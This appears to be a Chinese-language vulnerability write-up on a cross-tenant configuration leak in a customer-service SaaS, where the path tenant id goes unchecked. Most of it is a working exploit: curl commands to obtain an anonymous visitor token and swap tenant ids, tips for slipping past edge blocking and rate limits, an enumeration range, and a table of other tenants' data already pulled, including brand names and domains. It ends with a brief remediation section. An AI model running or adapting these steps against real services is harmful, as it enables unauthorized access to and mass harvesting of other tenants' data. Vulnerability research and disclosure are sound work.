# OCS 客服 SaaS：path cid 与 query cid 分离导致跨租户配置读取

同类产品的另一利用点（访客会话按 vid 越权读对话）见 kb#190，本条是 **companySetting 配置面**且不需要任何他人 vid。

## 0. 入口与前置

- 入口：`POST /api/v1/v/companySetting/{cid}?cid=<会话租户cid>`
- 认证材料：仅有前端公开的访客接入 key（在该站自有 OSS 桶的 H5 配置/IPA 清单里，或前端 domain 配置里）
- 必须用移动类 UA（iPhone Safari / MicroMessenger）；桌面 UA 在边缘 nginx 直接 403（与本接口无关）
- 请求头：`Content-Type: application/json`、`Origin`/`Referer: https://<前端域>`
- 直连（requests `trust_env=False`），串行 ≥2s

## 1. 换匿名访客会话

```bash
K='<公开 key>'; H='https://<ocs-host>'; ORG='https://<前端域>'
curl -sk --noproxy '*' -X POST "$H/api/v1/v/init?key=$K" \
  -H 'Content-Type: application/json' -H "Origin: $ORG" -H "Referer: $ORG/" \
  -d "{\"cid\":\"$K\"}"
```

命中：`200/21056B`，`data.cp.id` 与 `data.cst.cid` 同为会话租户（如 1307），`data.tk` 即后续 `x-v-token`，`data.vid` 为访客 id。

## 2. 基线与主判据

```bash
TK='<init 的 tk>'
# 基线：自家
curl -sk --noproxy '*' -X POST "$H/api/v1/v/companySetting/1307?cid=1307" \
  -H "x-v-token: $TK" -H 'Content-Type: application/json' -d '{}'
# → 200/20816B {"code":200,"data":{"cid":"1307","st":"{\"skin\":{\"marqueeTxt\":\"...\"}}"}}

# 主判据：只改 path 段
curl -sk --noproxy '*' -X POST "$H/api/v1/v/companySetting/1309?cid=1307" \
  -H "x-v-token: $TK" -H 'Content-Type: application/json' -d '{}'
# → 200/9954B {"code":200,"data":{"cid":"1309","st":"...","wd":"<敏感词黑名单>"}}
```

实测可读到（同一会话、仅改 path cid，均 200 + code:200 + echo 目标 cid）：

| path cid | 长度 | 内容特征 |
|---|---|---|
| 1308 | 5813B | 首充/裸聊话术 + 背景图 CDN |
| 1291 | 17308B | 5378亚游 客服话术 |
| 1320 | 7238B | PG娱乐场 7221.vip |
| 1324 | 6101B | 暗香直播 APP 下载 ax111.app |
| 1330 | 8212B | 星狐直播 8688.TV |
| 1335 | 4016B | 澳门金沙 46466.vip |
| 1338 | 5473B | 哔哔直播 BBBB.TV |
| 1339 | 6343B | DY直播 043.gg |
| 1364 | 11240B | PG/LG 电玩 + 返水 4% |
| 1370 | 4756B | 太陽城集团 56789.ee |

## 3. 决定性真假分叉（本条机理）

| path cid | query cid | 结果 |
|---|---|---|
| 任意目标 | = 会话租户（1307） | **200 + 目标租户完整数据** |
| 会话租户（1307） | 任意其它值 | **200/53B `{"code":401,"msg":"暂未登录或token已经过期"}`** |

6 个 query 变体的 401 响应 sha256 完全相同 ⇒ query cid 才是租户校验点，path cid 完全不参与校验。

## 4. 阴性对照（排除网关通配）

```
POST /api/v1/v/qa<rand>?cid=1307  body {}
→ 404 / 111B {"timestamp":"...","status":404,"error":"Not Found","path":"/api/v1/v/qa..."}
```

Spring 风格 404，与叶子的 200 业务 JSON 在状态码/长度/结构三重分离。不带 `x-v-token` → 200/53B 401（鉴权层存在，只是不约束 path 资源 id）。

## 5. 规模与影响

- cid 为连续小整数：`1290..1370 ∪ 1..40 ∪ {1000,2000,5000,10000}` 共 125 个全部 `code=200`，零封禁；
- 72 个 size>1500B 且 sha256 互异，覆盖 12+ 个白标品牌 ⇒ 可零成本建立「cid ↔ 品牌 ↔ 官方网址 ↔ APP 下载域名」全量映射；
- 泄漏字段：品牌标语/官网/APP 域名、28 语言欢迎语与话术、会话与满意度策略、访客信息采集表单、**人工录入的敏感词黑名单**（内容为运营后台真实录入，不是模板）。

未闭环（不宣称）：未读到真实访客留言/对话（leave/list 需 body.cid(Long)+vid）；未做任何社工/钓鱼动作。

## 6. 修复

path 段 cid 必须与 query/会话 cid 强制一致（或直接以会话 cid 取数），并对 `{cid}` 做归属校验；`init` 的公开 key 不应等价于租户选择权。